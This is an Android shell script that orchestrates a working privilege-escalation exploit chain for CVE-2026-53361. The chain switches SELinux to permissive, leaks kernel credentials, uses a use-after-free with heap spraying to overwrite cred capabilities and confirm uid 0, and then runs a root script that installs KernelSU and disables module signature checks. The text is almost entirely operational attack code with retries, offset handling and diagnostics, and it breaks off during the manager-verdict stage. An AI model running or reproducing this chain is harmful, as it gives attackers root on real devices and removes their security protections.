#!/system/bin/sh
# 9.458: CVE-2026-53361 可行性链（不含 KernelSU）。
#   safegate(selinux permissive) -> credleak -> 配对写 cap -> credchild 自证 uid=0
# 退出码 0 且最后一行 EK53361_RESULT=OK 才算成功。任何阶段失败都留证据再退出。
D=${EK53361_DIR:-/data/local/tmp/ek53361}
E=$D/EK-53361
P=$D/EK-53361.profile
PROG=/data/local/tmp/uaf_progress
CHILD=/data/local/tmp/credchild
# 9.731: 单实例锁 —— 两路同时打同一条 UAF 链会互踩 uaf_progress / credchild_* 这些全局固定名。
#   2026-12-17 真机正是在「App 点一次 + 手工再跑一次」之后掉线的形态，先互斥再谈成功率。
#   锁放 $D 之外（App 每轮 rm -rf $D 会把锁一起删掉），holder pid 已死（含重启残留）才就地接管。
# ---- 9.692（审计 FINAL §5 / a53361-P0-1）：permissive 是整机状态，本脚本自己写不回去 ----
#   safegate（下文 :164 起）由载荷在进程内把 /sys/fs/selinux/enforce 置 0；写回 1 需要 uid0，
#   而本脚本是 uid2000 —— 在这里写 trap 去写那个节点是无效的假动作。真正的回滚在 post.sh（uid0）
#   的幂等 restore_enforcing + EXIT/INT/TERM trap 里，所以「post 跑到」的路径没问题。
#   问题只在 R1/R11/R2/R3/R7/R13/R10/R6/R4/R5 这些早退点：机器留在 permissive，界面只说「失败」。
#   这里不再假装能修，只把事实钉成一行可判定标记（EXIT trap 覆盖全部出口），由 App 兜一次
#   setenforce 1，兜不住就把「重启或 su -c setenforce 1」如实写在失败原因里。
ENF_TOUCHED=""
note_enf() {
  [ -n "$ENF_TOUCHED" ] || return 0
  [ "$(cat /sys/fs/selinux/enforce 2>/dev/null)" = "1" ] && return 0
  echo "EK53361_ENFORCE_LEFT_PERMISSIVE=1"
  echo "[!] SELinux 仍是 permissive：本轮 safegate 把它置 0，退出前没有 uid0 进程在场写回。"
  echo "[!] 修法：重启一次，或 su -c setenforce 1（本脚本 uid2000，写不了 /sys/fs/selinux/enforce）。"
}
LOCK=/data/local/tmp/ek53361-run.lock
if ! mkdir "$LOCK" 2>/dev/null; then
  LPID=$(cat "$LOCK/pid" 2>/dev/null)
  case "$LPID" in ''|*[!0-9]*) LPID=0 ;; esac
  if [ "$LPID" -gt 0 ] 2>/dev/null && kill -0 "$LPID" 2>/dev/null; then
    echo "EK53361_BUSY=1 holder=$LPID"
    echo "EK53361_RESULT=R12 ok=0 why=busy_another_run"
    exit 12
  fi
  rm -rf "$LOCK" 2>/dev/null
  if ! mkdir "$LOCK" 2>/dev/null; then
    echo "EK53361_RESULT=R12 ok=0 why=lock_unavailable"
    exit 12
  fi
fi
echo $$ > "$LOCK/pid" 2>/dev/null
trap 'rm -rf "$LOCK" 2>/dev/null; note_enf' EXIT
trap 'rm -rf "$LOCK" 2>/dev/null; note_enf; exit 130' INT TERM HUP
chmod 755 "$E" 2>/dev/null
echo "EK53361_START engine=$E kernel=$(uname -r)"
if [ ! -f "$E" ]; then echo "EK53361_RESULT=R9 ok=0 why=engine_missing"; exit 9; fi
if [ ! -f "$P" ]; then echo "EK53361_RESULT=R9 ok=0 why=profile_missing"; exit 9; fi
# 审计 fail-closed：未拿到可解析 BTF/源码定论的 5.15 profile 带 chain2_enabled=0。
# 原生产资产把 cred 写目标与 uhid wait_queue_head.head 语义硬绑在旧假设上；在边界
# 未证实时连 safegate/credleak/capwrite 都不启动，不能靠旧 R3/R11 文案掩盖写错槽位。
if grep -Eq '^chain2_enabled[[:space:]]*=[[:space:]]*0[[:space:]]*$' "$P" 2>/dev/null; then
  echo "EK53361_PROFILE_BLOCK=chain2_unverified"
  echo "EK53361_RESULT=R9 ok=0 why=profile_chain2_blocked"
  exit 8
fi
rm -f /data/local/tmp/credinfo "$CHILD"_* /data/local/tmp/credchild_go_*
: > "$PROG"

# 9.459: 管理器包名由 App 通过 EK53361_MGR 传入；post.sh 是 uid0 下跑的装 ksud 脚本，
# 53361 引擎只从 env 读 EK53361_POST 再经 argv 传给 credchild -> execprobe -> sh post.sh。
MGR=${EK53361_MGR:-}
if [ -z "$MGR" ]; then echo "EK53361_RESULT=R9 ok=0 why=no_manager"; exit 9; fi
echo "EK53361_MGR=$MGR"
# ---- 9.487 precheck：先看这颗内核允不允许装模块，避免白烧一次 fire 名额 ----
#   硬拦（必然失败，且继续跑只会弄脏 kmalloc 状态）：modules_disabled=1、lockdown 非 none。
#   只警告（会影响成功率但不至于装不上）：init_on_alloc/init_on_free、slab_nomerge、页大小。
MD=$(cat /proc/sys/kernel/modules_disabled 2>/dev/null)
LK=$(cat /sys/kernel/security/lockdown 2>/dev/null)
PC=$(tr ' ' '\n' < /proc/cmdline 2>/dev/null)
IOA=$(printf '%s\n' "$PC" | grep -c '^init_on_alloc=1')
IOF=$(printf '%s\n' "$PC" | grep -c '^init_on_free=1')
SNM=$(printf '%s\n' "$PC" | grep -c '^slab_nomerge')
PS=$(getconf PAGE_SIZE 2>/dev/null)
[ -n "$PS" ] || PS=$(grep -i '^pagesize' /proc/cpuinfo 2>/dev/null | head -n 1 | tr -dc '0-9')
echo "EK53361_PRECHECK modules_disabled=$MD lockdown=$LK init_on_alloc=$IOA init_on_free=$IOF slab_nomerge=$SNM pagesize=$PS"
# 9.508: 把模块签名策略提前摊开（这里只读，不改；改在 post.sh 的 uid0 上下文里做）。
#   sig_enforce=1 且参数 0444 -> force：uid0 仍会拿到，但模块这关必拒，不再白跑 late-load。
#   sig_enforce=1 且参数 0644 -> toggleable：post.sh 会先关掉再 finit。
SE=$(cat /sys/module/module/parameters/sig_enforce 2>/dev/null)
SM=$(ls -l /sys/module/module/parameters/sig_enforce 2>/dev/null | awk '{print $1}')
echo "EK53361_PRECHECK_SIGN sig_enforce=${SE:-absent} mode=${SM:-absent}"
case "$SE" in
  1|[Yy]*)
    case "$SM" in
      -r-*) echo "EK53361_PRECHECK_WARN=sig_force_no_lkm（本轮会跑到 uid0；profile 带 sig_enforce_link 时先用原语清零再装，否则不装模块）" ;;
      -rw*) echo "EK53361_PRECHECK_NOTE=sig_enforce_toggleable（装模块前会先关掉）" ;;
      *) echo "EK53361_PRECHECK_NOTE=sig_enforce_on（权限位未知，post.sh 现场再判）" ;;
    esac ;;
esac
case "$MD" in 1)
  echo "EK53361_PRECHECK_BLOCK=modules_disabled"
  echo "EK53361_RESULT=R0 ok=0 why=precheck_modules_disabled"
  echo "[!] /proc/sys/kernel/modules_disabled=1：这颗内核已关闭模块加载，finit_module 必 EPERM。"
  echo "[!] 本链只能做到 uid0，装模块这条路在系统层面被关死了。"
  exit 7 ;;
esac
case "$LK" in
  none*) ;;
  "")
    echo "EK53361_PRECHECK_NOTE=lockdown-unreadable" ;;
  *)
    echo "EK53361_PRECHECK_BLOCK=lockdown"
    echo "EK53361_RESULT=R0 ok=0 why=precheck_lockdown"
    echo "[!] /sys/kernel/security/lockdown=$LK：lockdown LSM 会拒绝加载未签名模块。"
    exit 7 ;;
esac
[ "$IOA" -gt 0 ] && echo "EK53361_PRECHECK_WARN=init_on_alloc（堆喷命中率会下降）"
[ "$IOF" -gt 0 ] && echo "EK53361_PRECHECK_WARN=init_on_free"
[ "$SNM" -gt 0 ] && echo "EK53361_PRECHECK_WARN=slab_nomerge"
if [ -n "$PS" ] && [ "$PS" != "4096" ]; then
  echo "EK53361_PRECHECK_WARN=pagesize_$PS（profile 按 4k 标定，命中率会下降）"
fi
# 9.478: 与上游 harness/ksu_chain.sh 一致 —— 两个 cred 偏移从 profile 读，读不到才用默认 0x44/0x34
CRED_PERM_OFF=$(sed -n 's/^cred_fsuid_off=//p' "$P" 2>/dev/null)
CRED_BSET_OFF=$(sed -n 's/^cred_caps_off=//p' "$P" 2>/dev/null)
[ -n "$CRED_PERM_OFF" ] || CRED_PERM_OFF=0x34
[ -n "$CRED_BSET_OFF" ] || CRED_BSET_OFF=0x44
SPEC="$CRED_BSET_OFF,$CRED_PERM_OFF"
echo "EK53361_CRED_OFFS caps=$CRED_BSET_OFF fsuid=$CRED_PERM_OFF"
if [ -f "$D/post.sh" ]; then
  chmod 755 "$D/post.sh" 2>/dev/null
  chmod 0777 "$D" 2>/dev/null   # 9.463: post.sh runs as uid0 without CAP_DAC_OVERRIDE; $D must be world-writable
  # 9.7xx（审查 G1-02/G2-01）：被 exec 的字节钉死。期望值由 App 渲染进本脚本（字面量），
  #   与本轮实际下发的资产一一对应；脚本本身在 uid 2000 手里，改不了这三行。
  PIN_FAIL=0
  pin() {
    _want=$1; _f=$2; _lbl=$3
    if [ -z "$_lbl" ] || [ -z "$_f" ]; then
      PIN_FAIL=1; echo "EK53361_PIN=badargs what=$_lbl file=$_f"
      return 0
    fi
    if [ -z "$_want" ]; then return 0; fi
    if [ ! -f "$_f" ]; then PIN_FAIL=1; echo "EK53361_PIN=missing what=$_lbl file=$_f"; return 0; fi
    _got=$(sha256sum "$_f" 2>/dev/null | awk '{print $1}')
    if [ -z "$_got" ]; then _got=$(toybox sha256sum "$_f" 2>/dev/null | awk '{print $1}'); fi
    if [ -z "$_got" ]; then echo "EK53361_PIN=unavailable what=$_lbl"; return 0; fi
    if [ "$_got" = "$_want" ]; then echo "EK53361_PIN=ok what=$_lbl"; return 0; fi
    PIN_FAIL=1; echo "EK53361_PIN=mismatch what=$_lbl got=$_got want=$_want"
  }
  pin "__POST_SHA__" "$D/post.sh" post
  pin "__PROFILE_SHA__" "$P" profile
  pin "__ENGINE_SHA__" "$E" engine
  if [ "$PIN_FAIL" -ne 0 ]; then
    echo "EK53361_RESULT=R13 ok=0 why=payload_tampered"
    rmdir "$LOCK" 2>/dev/null
    exit 13
  fi
  export EK53361_POST="$D/post.sh"
  # 9.74（sc-kotlin 审计）：fallback 日志也必须清 —— post.sh 在 $D 不可写时会把日志落到
  #   /data/local/tmp/ek53361_post.log(.pid.log)，这两个名字全树没人删，上一轮的 OK 行会留着。
  rm -f "$D/ksu.done" "$D/post.log" /data/local/tmp/ek53361_post.log \
        /data/local/tmp/ek53361_post.pid.log /data/local/tmp/postexec_*.txt 2>/dev/null
  TS0=$(date +%s 2>/dev/null)
  echo "EK53361_POST=$EK53361_POST"
fi
# 9.692（审计 a53361-P0-2）：原来只判「post.log 里有 EK53361_POST_START ts=」这个前缀是否存在，
#   不与本轮 TS0 比较。上一轮遗留的 post.log（uid0 写的 0600，某些机型上 App 的 rm 清不掉）
#   带着同一行前缀 ⇒ 新一轮会把旧结论当本轮结论（R13 误报、甚至把旧 OK 当成功）。
#   这里取最后一条 POST_START 的 ts，必须 >= 本轮 TS0 才算本轮的身份证；拿不到 TS0 时退回旧行为。
post_is_this_run() {
  _f=$1
  [ -n "${TS0:-}" ] || return 0
  _ts=$(grep -o 'EK53361_POST_START ts=[0-9][0-9]*' "$_f" 2>/dev/null | tail -n 1 | sed 's/.*ts=//')
  case "$_ts" in ''|*[!0-9]*) return 1 ;; esac
  [ "$_ts" -ge "$TS0" ] 2>/dev/null || return 1
  return 0
}
ENF=$(cat /sys/fs/selinux/enforce 2>/dev/null)
ENF0=$ENF; echo "EK53361_ENF0=$ENF"
# 9.488：删掉 9.467 那个「每 boot 只能跑一轮」的守卫。它从来没有生效过 ——
# 当时只写了「文件存在就退出」的判断，全树没有任何地方创建那个标记文件。
# 而且真机实测同一 boot 连跑四轮、第四轮全绿，说明「第二轮必挂」不成立。
# 53361 内核侧没有 99491 那种 fire_guard/PARKED 名额，同一 boot 可以反复跑；
# 只有上一轮死在 anchor/uhid 阶段时，重启一次更稳 —— 仅提示，不拦。
BOOTID=$(cat /proc/sys/kernel/random/boot_id 2>/dev/null | tr -d " \n")
[ -n "$BOOTID" ] || BOOTID=$(cat /proc/sys/kernel/random/uuid 2>/dev/null | tr -d " \n")
echo "EK53361_BOOT=$BOOTID"
echo "EK53361_RERUN_NOTE=same-boot rerun allowed; reboot only if the last run died at anchor/uhid"
# 9.519（用户 m20195）：safegate 加硬超时 + 进度行。原版把整段输出重定向进文件，
#   300 轮里每轮都可能白等，界面一行都没有，用户只看到「一直卡这」。现在每 10 s 打一行
#   已耗时/日志字节数，180 s 未结束就杀掉并摊开 tail；TRACEFS 读不到时先明说。
TR_RAW=/sys/kernel/tracing/trace_pipe_raw
[ -r "$TR_RAW" ] || TR_RAW=/sys/kernel/debug/tracing/trace_pipe_raw
if [ -r "$TR_RAW" ]; then
  echo "EK53361_TRACEFS=ok $TR_RAW"
else
  echo "EK53361_TRACEFS=denied (safegate 必须读 trace_pipe_raw，读不到就一定跑不出结果)"
fi
if [ "$ENF" != "0" ]; then
  n=0
  while [ "$n" -lt 3 ]; do
    n=$((n+1))
    echo "EK53361_STAGE=safegate run=$n"
    rm -f "$D/safegate.log"
    "$E" --profile "$P" chain2 --attempts 300 --gate 0 --safegate 1 --target selinux >"$D/safegate.log" 2>&1 &
    SG=$!
    t=0
    while kill -0 "$SG" 2>/dev/null && [ "$t" -lt 1800 ]; do
      sleep 0.1
      t=$((t+1))
      if [ $((t % 100)) -eq 0 ]; then
        echo "EK53361_SAFEGATE_TRY=$((t / 10))s size=$(wc -c < "$D/safegate.log" 2>/dev/null)"
      fi
    done
    if kill -0 "$SG" 2>/dev/null; then
      kill -9 "$SG" 2>/dev/null
      echo "EK53361_SAFEGATE_TIMEOUT=1 after 180s"
      SGRC=timeout
    else
      wait "$SG" 2>/dev/null
      SGRC=$?
    fi
    echo "EK53361_SAFEGATE_RC=$SGRC"
    tail -n 6 "$D/safegate.log" 2>/dev/null
    ENF=$(cat /sys/fs/selinux/enforce 2>/dev/null)
    echo "EK53361_ENF=$ENF"
    [ "$ENF" = "0" ] && break
  done
fi
if [ "$ENF" != "0" ]; then
  echo "-- safegate tail --"
  tail -n 12 "$D/safegate.log" 2>/dev/null
  echo "EK53361_RESULT=R1 ok=0 why=still_enforcing"
  exit 1
fi
# 本轮确实把 enforcing 从非 0 关成 0 了；此后任何出口都由上面的 EXIT trap 检查一次。
if [ "$ENF0" != "0" ] && [ "$ENF" = "0" ]; then ENF_TOUCHED=1; fi

echo "EK53361_STAGE=credleak"
# 9.495: 这里原有一行 date > "$MARK"（9.467 的「每 boot 一次」守卫）。9.488 删守卫后 $MARK 已空，
#   每轮只会在日志里刷两条 "can't create : No such file or directory"，删掉。
"$E" --profile "$P" chain2 --attempts 1 --gate 0 --wtarg credleak >"$D/credleak.log" 2>&1
echo "EK53361_CREDLEAK_RC=$?"
tail -n 8 "$D/credleak.log" 2>/dev/null
TOKEN=$(cut -d' ' -f1 /data/local/tmp/credinfo 2>/dev/null)
CPID=$(cut -d' ' -f2 /data/local/tmp/credinfo 2>/dev/null)
echo "EK53361_CRED token=$TOKEN pid=$CPID"
if [ -z "$TOKEN" ]; then
  if grep -q "anchor leak failed" "$D/credleak.log" 2>/dev/null; then
    echo "EK53361_RESULT=R11 ok=0 why=anchor_leak_failed"
    echo "[!] uhid anchor 泄漏没中：这台机本次开机的 kmalloc-16k / uhid 状态已经脏了"
    echo "[!]（常见于同一 boot 里跑过第二轮）。重启后再点一次；如仍失败，把这份日志发我。"
    exit 1
  fi
  echo "EK53361_RESULT=R2 ok=0 why=no_credinfo"
  exit 1
fi

fired() { grep -c safe_fired "$PROG" 2>/dev/null | head -1; }
BEFORE=$(fired)
[ -n "$BEFORE" ] || BEFORE=0
hit=0
n=0
while [ "$n" -lt 8 ]; do
  n=$((n+1))
  echo "EK53361_STAGE=capwrite run=$n"
  "$E" --profile "$P" chain2 --attempts 200 --gate 0 --safegate 1 --skbhost 1 --wtarg "credinfo:$SPEC" --target coremode >"$D/capwrite.log" 2>&1
  AFTER=$(fired)
  [ -n "$AFTER" ] || AFTER=0
  echo "EK53361_CAPWRITE run=$n before=$BEFORE after=$AFTER"
  if [ "$AFTER" -gt "$BEFORE" ]; then hit=1; break; fi
  BEFORE=$AFTER
done
if [ "$hit" != "1" ]; then
  echo "-- capwrite tail --"
  tail -n 12 "$D/capwrite.log" 2>/dev/null
  echo "EK53361_RESULT=R3 ok=0 why=cap_write_miss"
  exit 1
fi

# 9.73x（2026-12-17 23:59 App 日志）：slide 原来在 credchild 交 report 之后才写 $D/slide，
#   而 credchild 一拿到 uid0 就 exec post.sh —— post.sh 进 bindko 时 slide 还不存在，
#   bindko 以 no-slide-or-ksyms 跳过，未绑定的 UND 符号让 finit_module 回 ENOENT（loadko rc=-1）。
#   顺序改成：先把 slide 落盘，再放 go marker（post.sh 的唯一启动开关）。
SL=$(grep -h -o 'EK53361_SLIDE=0x[0-9a-f]*' "$D/safegate.log" "$D/capwrite.log" 2>/dev/null | tail -n 1 | sed 's/.*=//')
if [ -z "$SL" ]; then
  for f in "/data/local/tmp/ek53361_slide" "/data/local/tmp/cve53361_slide" "$D/slide"; do
    if [ -s "$f" ]; then SL=$(tr -d '[:space:]' < "$f"); break; fi
  done
fi
# 9.73y（2026-12-18 00:21 App 日志）：上一轮已经出现过「SLIDE_FILE 打印了值，post 里仍是 absent」——
#   post 的 _slide_pick 只判 [ -s ]，tr 读失败（或内容全空白）也算成功返回，于是拿到空值、连 WAIT 行都没有。
#   这里先校验再落盘，并同时写两个位置 + 导出 env，post 侧三条通道任取其一。
# 9.74f: 两个日志是 post 侧第三条取值通道（grep EK53361_SLIDE=0x…），它们是 uid2000 + umask 077
#   落出来的 0600。post 的 uid0 子进程 cap_bset 没铺满 CAP_DAC_OVERRIDE，DAC 照常生效 ⇒ 打不开。
#   这里一并放开读权限，三条通道才真的都在。
chmod 0644 "$D/capwrite.log" "$D/safegate.log" 2>/dev/null
case "$SL" in
  0x[0-9a-f][0-9a-f][0-9a-f][0-9a-f]*) : ;;
  *) SL="" ;;
esac
if [ -n "$SL" ]; then
  printf '%s\n' "$SL" > "$D/slide" 2>/dev/null
  chmod 0644 "$D/slide" 2>/dev/null
  printf '%s\n' "$SL" > /data/local/tmp/ek53361_slide 2>/dev/null
  chmod 0644 /data/local/tmp/ek53361_slide 2>/dev/null
  # 9.74：这里 export 没用 —— 引擎在 :141/:201 就 fork 完了，之后新增的 env 到不了 credchild。
  #   真正生效的是上面两个文件（$D/slide 与 /data/local/tmp/ek53361_slide）；post 侧仍读 env 只当先手。
  # 9.74g: 写者身份已知（uid2000），写完立刻自己回读一次；对不上就当场报，别等 post 侧塌成 absent。
  _rb=$(cat "$D/slide" 2>/dev/null)
  [ "$_rb" = "$SL" ] && echo "EK53361_SLIDE_READBACK=ok" || echo "EK53361_SLIDE_READBACK=fail (wrote $SL read back ${_rb:-none})"
  echo "EK53361_SLIDE_FILE=$D/slide $SL"
else
  echo "EK53361_SLIDE_FILE=none"
fi

echo "EK53361_STAGE=proof"
R5WHY=marker_unseen
# 9.531: go marker 原来用 ": >" 写 0 B 空文件。credchild 侧用 Path::exists() 判定，
#   但 0 B 文件在部分 SELinux/文件系统状态下 stat 会失败（exists 静默 false），
#   子进程就会白等 1 小时。上游 ksu_chain.sh:145 写的是 "1"，这里对齐并回读大小。
printf '1\n' > "/data/local/tmp/credchild_go_$TOKEN" 2>/dev/null
GOSZ=$(wc -c < "/data/local/tmp/credchild_go_$TOKEN" 2>/dev/null)
echo "EK53361_GO_MARKER=/data/local/tmp/credchild_go_$TOKEN size=${GOSZ:-?}"
i=0
while [ "$i" -lt 1200 ]; do
  [ -s "$CHILD"_"$TOKEN".txt ] && break
  sleep 0.1
  i=$((i+1))
  # 9.531: 每 50 tick（约 7 s）打一次心跳，能看出子进程还在不在，
  #   而不是等 120 s 后才知道没结果。
  if [ $((i % 50)) -eq 0 ]; then
    if [ -n "$CPID" ] && [ -d "/proc/$CPID" ]; then AL=1; else AL=0; fi
    echo "EK53361_PROOF_TICK=$i alive=$AL"
  fi
  # 9.531: 子进程只在启动时 stat 一次 marker（上游是轮询，本链是单次 wait 循环）。
  #   若第一次写入与它的 stat 撞在同一个 inode 未落盘的窗口里，它就会白等到 1 小时。
  #   这里每 20 tick（约 2 s）重写一次，把「一次性握手」变成「持续握手」。
  if [ $((i % 20)) -eq 0 ]; then
    printf '1\n' > "/data/local/tmp/credchild_go_$TOKEN" 2>/dev/null
  fi
done
echo "EK53361_PROOF_WAIT_TICKS=$i"
tail -n 6 "$D/capwrite.log" 2>/dev/null
# 9.531: 等不到 report 时，原来只有 capwrite 的尾巴，看不出子进程是"没看见 marker"
#   还是"看见了但死了"。这里补齐 credleak 后段 + /proc 存活 + 落地文件三组证据。
if [ ! -s "$CHILD"_"$TOKEN".txt ]; then
  echo "-- credleak tail --"
  tail -n 24 "$D/credleak.log" 2>/dev/null
  # 9.531: 子进程的 println 直接落在 credleak.log（fd1 继承）。
  #   全量 grep 一遍，比 tail 24 行可靠——引擎在 credleak 后段还会刷很多行。
  echo "EK53361_CHILD_SAID=$(grep -c 'credchild-proof' "$D/credleak.log" 2>/dev/null)"
  grep 'credchild\|credleak' "$D/credleak.log" 2>/dev/null | tail -n 12
  echo "-- child probe --"
  echo "EK53361_CHILD_PID=$CPID"
  if [ -n "$CPID" ] && [ -d "/proc/$CPID" ]; then
    echo "EK53361_CHILD_ALIVE=1"
    grep -E '^(Name|State|Tgid|Uid|Gid|CapEff|CapPrm|CapBnd|SigQ|Seccomp):' "/proc/$CPID/status" 2>/dev/null
    echo "EK53361_CHILD_CMDLINE=$(tr '\0' ' ' < "/proc/$CPID/cmdline" 2>/dev/null)"
    # 9.531: 子进程的 SELinux 域决定它能不能 stat/写 /data/local/tmp；
    #   域不对时 exists() 静默 false，就会白等 1 小时。
    echo "EK53361_CHILD_SID=$(cat "/proc/$CPID/attr/current" 2>/dev/null)"
    echo "EK53361_SELF_SID=$(cat /proc/self/attr/current 2>/dev/null)"
    echo "EK53361_CHILD_MNTNS=$(readlink "/proc/$CPID/ns/mnt" 2>/dev/null) SELF_MNTNS=$(readlink /proc/self/ns/mnt 2>/dev/null)"
  else
    echo "EK53361_CHILD_ALIVE=0"
  fi
  echo "-- credchild files --"
  ls -l /data/local/tmp/credchild* 2>/dev/null
  ls -ldZ /data/local/tmp 2>/dev/null
  # 9.531: 子进程被内核干掉（OOM/avc/信号）时 /proc 里什么都不剩，
  #   只能靠内核环与 crash buffer 说话。dmesg 受限就自动跳过。
  echo "-- kernel log --"
  dmesg 2>/dev/null | grep -iE 'credchild|avc: *denied|out of memory|oom-kill|segfault' | tail -n 12
  echo "-- crash buffer --"
  logcat -d -b crash -t 30 2>/dev/null | tail -n 20
  echo "EK53361_CREDINFO=$(cat /data/local/tmp/credinfo 2>/dev/null)"
  # 9.531: 把 R5 拆成三种可区分的失败，别都报 no_child_report
  #   child_gone   = 子进程已不在（被 OOM/SELinux/信号杀掉），它根本没机会写 report
  #   child_stuck  = 子进程还活着但没出 report（卡在 capset/mount，或没看见 go marker）
  if [ -n "$CPID" ] && [ -d "/proc/$CPID" ]; then
    R5WHY=child_stuck
  else
    R5WHY=child_gone
  fi
  echo "EK53361_R5_WHY=$R5WHY"
fi
# 9.66x（2026-12-17 KowSU 真机日志）：credchild 一旦拿到 uid 0，它落的 report 就是
#   root:shell 0600 —— 本脚本自己是 shell（uid 2000），cat/grep 全是 Permission denied，
#   旧代码据此报 R4 child_not_uid0，把「已经提权成功」误判成失败。
#   判据改成两条任一成立：可读且含 uid=0 / 属主就是 root（只有 uid 0 能创建 root 属主文件）。
CHF="$CHILD"_"$TOKEN".txt
if [ -s "$CHF" ]; then
  CH_UID=$(stat -c %u "$CHF" 2>/dev/null)
  case "$CH_UID" in ''|*[!0-9]*) CH_UID=unknown ;; esac
  echo "EK53361_CHILD_REPORT_UID=$CH_UID mode=$(stat -c %a "$CHF" 2>/dev/null) size=$(stat -c %s "$CHF" 2>/dev/null)"
  UID0=0
  if [ -r "$CHF" ] && grep -q "uid=0" "$CHF" 2>/dev/null; then
    UID0=1
  elif [ "$CH_UID" = "0" ]; then
    UID0=1
    echo "EK53361_CHILD_REPORT=unreadable_root_owned"
  fi
  echo "-- credchild report --"
  if [ -r "$CHF" ]; then cat "$CHF"; else echo "(root-only; owner uid $CH_UID mode $(stat -c %a "$CHF" 2>/dev/null))"; fi
  if [ "$UID0" -eq 1 ]; then
    # uid=0 拿到后 credchild 会 exec sh post.sh 装 ksud；等它落 ksu.done 再判总体。
    # slide 已在 go marker 之前落盘（见上面 9.73x）。这里只在缺失时补一次，绝不覆盖已有值。
    if [ ! -s "$D/slide" ]; then
      SL=$(grep -h -o 'EK53361_SLIDE=0x[0-9a-f]*' "$D/safegate.log" "$D/capwrite.log" 2>/dev/null | tail -n 1 | sed 's/.*=//')
      if [ -n "$SL" ]; then
        printf '%s\n' "$SL" > "$D/slide" 2>/dev/null
        chmod 0644 "$D/slide" 2>/dev/null
        chmod 0644 "$D/capwrite.log" "$D/safegate.log" 2>/dev/null
        echo "EK53361_SLIDE_FILE=$D/slide late $SL"
      else echo "EK53361_SLIDE_FILE=none"; fi
    fi
echo "EK53361_STAGE=ksud"
    k=0
    stall=0
    last=-1
    # 9.479: 不再盲等 180 s。三种退出：post.sh 落了 ksu.done、post.log 已出现终局行、
    #        或者 post.log 连续 30 s 没有新字节（说明它卡住或已死）。
    while [ "$k" -lt 1800 ]; do
      [ -f "$D/ksu.done" ] && break
      # 9.73x：post.log 是 post.sh（uid0）写的，落 ksu.done 之前一直是 0600 —— 直接重定向
      #   会让 shell 打一串 "can't open …: Permission denied"（2026-12-17 23:59 真机日志里 24 行）。
      #   用 -r 先判可读，读不到就当本轮还没产出。
      if [ -r "$D/post.log" ] && post_is_this_run "$D/post.log"; then
        grep -q 'EK53361_KSU_RESULT=' "$D/post.log" 2>/dev/null && break
        sz=$(wc -c < "$D/post.log" 2>/dev/null)
      else
        sz=0
      fi
      [ -n "$sz" ] || sz=0
      if [ "$sz" = "$last" ]; then
        stall=$((stall+1))
      else
        stall=0
        last=$sz
      fi
      if [ "$stall" -ge 900 ]; then   # 9.74: 90 s；post.sh 的 late-load 单步就有 60 s，30 s 会误杀慢但正常的一轮
        echo "EK53361_POSTLOG_STALL_STOP=$stall ticks size=$sz"
        break
      fi
      sleep 0.1
      k=$((k+1))
    done
    # 9.461: 无论成没成，都把证据摊开 —— 上一版（9.459）日志到这里就断了，
    # 分不清是 post.sh 没执行、还是执行了但 ksud 起不来。
    echo "EK53361_KSU_WAIT_TICKS=$k"
    EP="/data/local/tmp/execprobe_$TOKEN.txt"
    if [ -f "$EP" ]; then
      echo "-- execprobe --"
      if [ -r "$EP" ]; then cat "$EP"; else echo "EK53361_EXECPROBE_UNREADABLE=$(stat -c '%u %a' "$EP" 2>/dev/null)"; fi
    else
      echo "EK53361_EXECPROBE=missing $EP"
    fi
    PE="/data/local/tmp/postexec_$TOKEN.txt"
    if [ -f "$PE" ]; then
      echo "-- postexec --"
      if [ -r "$PE" ]; then cat "$PE"; else echo "EK53361_POSTEXEC_UNREADABLE=$(stat -c '%u %a' "$PE" 2>/dev/null)"; fi
    else
      echo "EK53361_POSTEXEC=missing $PE"
    fi
    echo "-- dir --"
    ls -l "$D" 2>/dev/null
    PL=""
    for f in "$D/post.log" /data/local/tmp/ek53361_post.log; do
      [ -f "$f" ] && PL="$f" && break
    done
    if [ -n "$PL" ]; then
      echo "EK53361_POSTLOG=$PL"
      echo "-- post.log --"
      if [ -r "$PL" ]; then tail -n 160 "$PL"; else echo "EK53361_POSTLOG_UNREADABLE=$(stat -c '%u %a' "$PL" 2>/dev/null)"; fi
    else
      echo "EK53361_POSTLOG=missing"
      echo "EK53361_LOGPATH=$(cat /data/local/tmp/ek53361_logpath 2>/dev/null)"
    fi
    if [ -z "$PL" ] && [ -f "$PE" ]; then
      echo "EK53361_RESULT=R8 ok=0 why=post_exec_failed"
      exit 1
    fi
    if [ ! -f "$EP" ]; then
      echo "EK53361_RESULT=R7 ok=0 why=post_never_ran"
      exit 1
    fi
    # 9.74：跨轮假 OK 的最后一道闸 —— 认不到本轮的身份行，就不许把任何 KSU_RESULT 当本轮结论。
    if ! post_is_this_run "$PL"; then
      echo "EK53361_POSTLOG_STALE=1 pl=$PL ts0=${TS0:-none}"
      echo "EK53361_RESULT=R13 ok=0 why=postlog_not_from_this_run"
      exit 1
    fi
    KRES=$(grep -h 'EK53361_KSU_RESULT=' "$PL" 2>/dev/null | tail -n 1)
    echo "EK53361_KSU_VERDICT=$KRES"
    # ---- 9.678：管理器认领不再是字面量 ----
    #   9.677 之前这里把管理器态写成字面量 unverified，全链从未看过内核到底认没认 —— 而 9.677 真机
    #   恰恰是 su 可用、管理器 UI 显示未安装。现在只认 post.sh 落盘的 dmesg 证据
    #   （EK53361_MGR_STATE=，最后一次为准）：
    #     crowned   → 内核打出本 pkg 的 "Crowning manager: <pkg>(uid=<uid>)"，registered
    #     denied13  → 内核明确报 packages.list 打不开（-13）：这是 su 能用却认不到的原因
    #     其它/缺失 → 仍报 unverified，但带证据名，不再假装也从不假装已注册
    MGR_F=unverified
    MGR_EV=no_post_evidence
    MGR_U=""
    if [ -n "$PL" ]; then
      MGRI=$(grep -h 'EK53361_MGR_STATE=' "$PL" 2>/dev/null | tail -n 1)
      case "$MGRI" in
        *"EK53361_MGR_STATE=crowned"*)
          MGR_F=registered; MGR_EV=crowning_dmesg
          MGR_U=$(printf '%s' "$MGRI" | sed -n 's/.* uid=\([0-9][0-9]*\).*/\1/p') ;;
        *"EK53361_MGR_STATE=denied13"*) MGR_F=unverified; MGR_EV=packages_list_denied13 ;;
        *"EK53361_MGR_STATE="*)
          MGR_EV=$(printf '%s' "$MGRI" | sed -n 's/.*EK53361_MGR_STATE=\([A-Za-z0-9_]*\).*/\1/p')
          [ -n "$MGR_EV" ] || MGR_EV=unknown_state ;;
      esac
    fi
    MGRX="mgr=$MGR_F mgr_evidence=$MGR_EV"
    [ -n "$MGR_U" ] && MGRX="$MGRX mgr_uid=$MGR_U"
    echo "EK53361_MGR_VERDICT=$MGR_F evidence=$MGR_EV"
